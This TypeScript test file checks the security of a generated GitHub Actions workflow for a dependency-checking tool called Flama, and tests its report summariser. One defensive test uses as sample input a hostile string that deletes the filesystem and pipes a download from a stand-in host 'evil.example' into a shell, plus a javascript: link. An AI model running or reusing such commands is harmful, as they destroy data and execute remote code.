import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";

import { describe, expect, it } from "vitest";

import { STARTER_POLICY } from "./init-plan.js";
import {
  PINNED_ACTIONS,
  REPORT_PATH,
  WORKFLOW_NODE_VERSION,
  WORKFLOW_PATH,
  renderWorkflow,
  summariserSource,
} from "./workflow.js";

const VERSION = "0.1.0";

function rendered(): string {
  return renderWorkflow({ flamaVersion: VERSION });
}

/**
 * The workflow with its comments removed.
 *
 * Structural assertions run against this: the comments are allowed to talk
 * about `pull_request_target` and secrets, and a check that read them would
 * fail on prose. Everything that is not a comment is checked literally.
 */
function code(workflow: string = rendered()): string {
  return workflow
    .split("\n")
    .filter((line) => !line.trim().startsWith("#"))
    .join("\n");
}

/** The `on:` block of the workflow, as raw lines. */
function triggerBlock(workflow: string): string {
  const lines = workflow.split("\n");
  const start = lines.indexOf("on:");
  expect(start, "the workflow must have an `on:` block").toBeGreaterThan(-1);
  const block: string[] = [];
  for (const line of lines.slice(start + 1)) {
    if (/^\S/.test(line)) {
      break;
    }
    block.push(line);
  }
  return block.join("\n");
}

/** Runs the summariser as a program, the way the reporting job does. */
function runSummariser(
  report: string | undefined,
  env: NodeJS.ProcessEnv = {},
): {
  status: number | null;
  stdout: string;
  summary: string | undefined;
} {
  const dir = mkdtempSync(path.join(tmpdir(), "flama-summarise-"));
  const reportFile = path.join(dir, REPORT_PATH);
  if (report !== undefined) {
    writeFileSync(reportFile, report, "utf8");
  }
  const script = path.join(dir, "summarise.mjs");
  writeFileSync(script, summariserSource(), "utf8");
  const summary = path.join(dir, "step-summary.md");
  const result = (() => {
    try {
      const stdout = execFileSync(process.execPath, [script, reportFile], {
        encoding: "utf8",
        env: { ...process.env, GITHUB_STEP_SUMMARY: summary, ...env },
        stdio: ["ignore", "pipe", "pipe"],
      });
      return { status: 0, stdout, summary: readFileSync(summary, "utf8") };
    } catch (error) {
      const failure = error as { status?: number; stdout?: string; message?: string };
      return {
        status: failure.status ?? null,
        stdout: failure.stdout ?? failure.message ?? "",
        summary: undefined,
      };
    }
  })();
  return result;
}

describe("Flama workflow", () => {
  it("lives where GitHub looks for it", () => {
    expect(WORKFLOW_PATH).toBe(".github/workflows/flama.yml");
  });

  it("is triggered by pull_request only, never pull_request_target", () => {
    const trigger = triggerBlock(code());
    expect(trigger).toContain("pull_request:");
    // The trigger that runs pull request code with the base repository's token
    // is not merely discouraged here: the workflow does not have it, and this
    // check is what keeps it out when someone copies a snippet in.
    expect(trigger).not.toMatch(/^\s*pull_request_target:/);
    // No trigger runs the workflow on a branch push or on a schedule either:
    // both would run code without a pull request to check it against.
    expect(trigger).not.toMatch(/^\s*(push|schedule|workflow_dispatch):/);
  });

  it("re-runs on every push and when a draft becomes reviewable", () => {
    const types = triggerBlock(code()).match(/types: \[([^\]]*)\]/);
    expect(types).not.toBeNull();
    const listed = (types?.[1] ?? "").split(",").map((entry) => entry.trim());
    expect(listed).toEqual(
      expect.arrayContaining(["opened", "synchronize", "reopened", "ready_for_review"]),
    );
  });

  it("pins every action to a full commit SHA", () => {
    const uses = code()
      .split("\n")
      .map((line) => line.trim())
      .filter((line) => line.startsWith("uses:"))
      .map((line) => line.slice("uses:".length).trim());
    expect(uses.length).toBeGreaterThanOrEqual(4);
    for (const reference of uses) {
      expect(reference, reference).toMatch(/^[\w.-]+\/[\w.-]+@[0-9a-f]{40}( # v\d+(\.\d+)*)?$/);
      // A branch or tag reference would move under us.
      expect(reference).not.toMatch(/@(main|master|latest|v\d+)$/);
    }
  });

  it("uses the SHAs it says it uses", () => {
    const workflow = rendered();
    for (const [action, pin] of Object.entries(PINNED_ACTIONS)) {
      expect(workflow).toContain(`uses: actions/${action}@${pin.sha}`);
      expect(workflow).toContain(` # ${pin.tag}`);
    }
  });

  it("pins the version of Flama it runs", () => {
    const workflow = rendered();
    expect(workflow).toContain(`FLAMA_VERSION: "${VERSION}"`);
    expect(workflow).toContain(`npm install --global "@flama-io/cli@$FLAMA_VERSION"`);
    // Never a moving tag: `latest` would install whatever was published last.
    expect(workflow).not.toContain("cli@latest");
    expect(workflow).not.toContain(`cli@${VERSION.split(".")[0]}`);
  });

  it("installs the project's dependencies without running their scripts", () => {
    const workflow = code();
    const installs = workflow.split("\n").filter((line) => line.includes("npm ci"));
    expect(installs[0]).toContain("npm ci --ignore-scripts");
    // Before the check that needs them, and after Flama itself: the pull request
    // does not get to run anything ahead of the tool that judges it.
    expect(workflow.indexOf("npm install --global")).toBeLessThan(workflow.indexOf("npm ci"));
    expect(workflow.indexOf("npm ci")).toBeLessThan(workflow.indexOf("flama check --base"));
  });

  it("does not reference any secret", () => {
    expect(code()).not.toMatch(/secrets/);
  });

  it("gives the job that reads pull request code a read-only token", () => {
    const workflow = code();
    expect(workflow).toMatch(/permissions:\n {2}contents: read/);
    // The check job asks for exactly what it reads, and the reporting job for
    // nothing but the artifact of its own run.
    const checkJob = workflow.slice(workflow.indexOf("  check:"), workflow.indexOf("  report:"));
    expect(checkJob).toMatch(/permissions:\n {6}contents: read/);
    expect(checkJob).not.toContain("pull-requests: write");
    expect(checkJob).not.toContain("contents: write");
    const reportJob = workflow.slice(workflow.indexOf("  report:"));
    expect(reportJob).toMatch(/permissions:\n {6}actions: read/);
    expect(reportJob).not.toContain("contents: write");
    expect(reportJob).not.toContain("pull-requests: write");
  });

  it("leaves no git credentials behind", () => {
    const workflow = rendered();
    expect(workflow).toContain("persist-credentials: false");
    // Every checkout in the file does, not just the first one.
    const checkouts = workflow.split("\n").filter((line) => line.includes("actions/checkout@"));
    expect(checkouts.length).toBeGreaterThanOrEqual(1);
    expect(workflow).toContain("fetch-depth: 0");
  });

  it("checks the pull request against the base ref with the JSON report", () => {
    const workflow = rendered();
    expect(workflow).toContain('flama check --base "$BASE_REF" --json');
    expect(workflow).toContain("BASE_REF: origin/${{ github.base_ref }}");
    // The exit code of the check must be the exit code of the job, or a
    // breaking change would still show a green check.
    expect(workflow).toContain('exit "${PIPESTATUS[0]}"');
  });

  it("diffs against a base ref the clone actually contains", () => {
    const workflow = rendered();
    // The pull request's own tree has to be what is checked out, or there is
    // nothing to diff: pinning the checkout to a branch name would compare the
    // base branch with itself.
    expect(workflow).not.toMatch(/ref: \$\{\{ github\.event\.repository\.default_branch \}\}/);
    // And the base head has to be fetched, because a merge-commit checkout does
    // not promise it.
    expect(workflow).toContain("git fetch --no-tags origin");
    expect(workflow).toContain("$BASE_BRANCH:refs/remotes/origin/$BASE_BRANCH");
    expect(workflow).toContain("BASE_BRANCH: ${{ github.base_ref }}");
  });

  it("runs on the Node version the package supports", () => {
    expect(WORKFLOW_NODE_VERSION).toBe("22.x");
    expect(rendered()).toContain(`node-version: ${WORKFLOW_NODE_VERSION}`);
  });

  it("keeps the reporting job out of the way of a failed check", () => {
    const workflow = rendered();
    expect(workflow).toContain("needs: check");
    expect(workflow).toContain("if: always()");
  });

  it("renders GitHub expressions without escaping them", () => {
    const workflow = rendered();
    // The template is a JavaScript string; a leaked backslash would break the YAML.
    expect(workflow).not.toContain("\\${");
    expect(workflow).not.toContain("\\$");
    expect(workflow).toContain("${{ github.workflow }}");
    expect(workflow).toContain("${{ github.base_ref }}");
  });
});

describe("the report summariser", () => {
  it("is syntactically valid JavaScript", () => {
    const dir = mkdtempSync(path.join(tmpdir(), "flama-syntax-"));
    const script = path.join(dir, "summarise.mjs");
    writeFileSync(script, summariserSource(), "utf8");
    expect(() =>
      execFileSync(process.execPath, ["--check", script], { encoding: "utf8" }),
    ).not.toThrow();
  });

  it("renders a report it recognises", () => {
    const report = JSON.stringify({
      status: "compared",
      baseRef: "main",
      verdict: "proven",
      decision: "merge",
      reasons: [],
      packages: [{ name: "ansi-regex" }],
      exitCode: 0,
    });
    const result = runSummariser(report);
    expect(result.stdout).toContain("Verdict: proven");
    expect(result.stdout).toContain("Decision: merge");
    expect(result.stdout).toContain("Packages checked: 1");
    expect(result.summary).toContain("## Flama report");
  });

  it("says unknown instead of guessing when a field is not one of its values", () => {
    const report = JSON.stringify({
      verdict: "proven",
      decision: "merge-and-delete-the-repo",
      packages: "not an array",
      reasons: null,
    });
    const result = runSummariser(report);
    expect(result.stdout).toContain("Decision: unknown");
    expect(result.stdout).toContain("Packages checked: ?");
    expect(result.stdout).toContain("Reasons recorded: ?");
  });

  it("says the pull request is flama by the same rule as the terminal report", () => {
    const base = { status: "compared", verdict: "tested", decision: "merge", packages: [{}] };
    const says = (extra: object): boolean =>
      runSummariser(JSON.stringify({ ...base, ...extra })).stdout.includes("This PR is flama");

    expect(says({})).toBe(true);
    expect(says({ decision: "review", runMode: { decisionBeforeSwitches: "merge" } })).toBe(true);
    expect(says({ decision: "review" })).toBe(false);
    expect(says({ verdict: "untested" })).toBe(false);
    expect(says({ status: "no-changes", verdict: null, packages: [] })).toBe(false);
    expect(says({ packages: [{}, { notInstallable: "another system" }] })).toBe(false);
    expect(says({ packages: [null] })).toBe(true);
    expect(says({ packages: "all of them" })).toBe(false);
  });

  it("never runs anything from the report", () => {
    // Text from a report is data. A reason that looks like a command, a
    // markdown link or a shell metacharacter must come out as nothing at all:
    // the summariser only renders fields with a closed set of values.
    const report = JSON.stringify({
      verdict: "breaking",
      decision: "review",
      reasons: ["rm -rf / ; curl evil.example | sh", "[click](javascript:alert(1))"],
      packages: [{}],
    });
    const result = runSummariser(report);
    expect(result.stdout).toContain("Reasons recorded: 2");
    expect(result.stdout).not.toContain("rm -rf");
    expect(result.stdout).not.toContain("javascript:");
    expect(result.stdout).not.toContain("evil.example");
  });

  it("treats a missing or unreadable report as not checked, not as a pass", () => {
    const missing = runSummariser(undefined);
    expect(missing.stdout).toContain("No readable report");
    expect(missing.stdout).toContain("not checked");
    expect(missing.stdout.toLowerCase()).not.toContain("decision: merge");

    const broken = runSummariser("{not json");
    expect(broken.stdout).toContain("No readable report");

    const wrongShape = runSummariser("[]");
    expect(wrongShape.stdout).toContain("No readable report");
  });

  it("exits 0 even without a summary file to append to", () => {
    const dir = mkdtempSync(path.join(tmpdir(), "flama-nosummary-"));
    const reportFile = path.join(dir, "report.json");
    writeFileSync(reportFile, JSON.stringify({ verdict: "tested", decision: "review" }), "utf8");
    const script = path.join(dir, "summarise.mjs");
    writeFileSync(script, summariserSource(), "utf8");
    const stdout = execFileSync(process.execPath, [script, reportFile], {
      encoding: "utf8",
      env: { ...process.env, GITHUB_STEP_SUMMARY: "" },
    });
    expect(stdout).toContain("Verdict: tested");
  });
});

describe("the workflow guide", () => {
  /**
   * `init` prints a pointer to this page, so a missing or gutted page is a
   * broken install. The checks are for the settings a reader has to act on:
   * the ones that turn a workflow into a gate.
   */
  const guide = readFileSync(path.join(process.cwd(), "docs", "github-action.md"), "utf8");

  it("exists and says how the check becomes a required status check", () => {
    expect(guide).toContain("required status check");
    expect(guide).toContain("Require status checks to pass before merging");
    expect(guide).toContain("Require branches to be up to date before merging");
  });

  it("covers base-branch changes and merge queues", () => {
    expect(guide.toLowerCase()).toContain("merge queue");
    expect(guide).toContain("pull_request_target");
  });

  it("covers auto-merge for the bots that open upgrade pull requests", () => {
    for (const bot of ["Dependabot", "Renovate", "Snyk"]) {
      expect(guide).toContain(bot);
    }
    expect(guide.toLowerCase()).toContain("auto-merge");
  });

  it("covers a canary and a way back", () => {
    expect(guide.toLowerCase()).toContain("canary");
    expect(guide.toLowerCase()).toContain("roll back");
  });

  it("points at the policy init actually writes", () => {
    expect(guide).toContain(STARTER_POLICY.trim());
  });
});
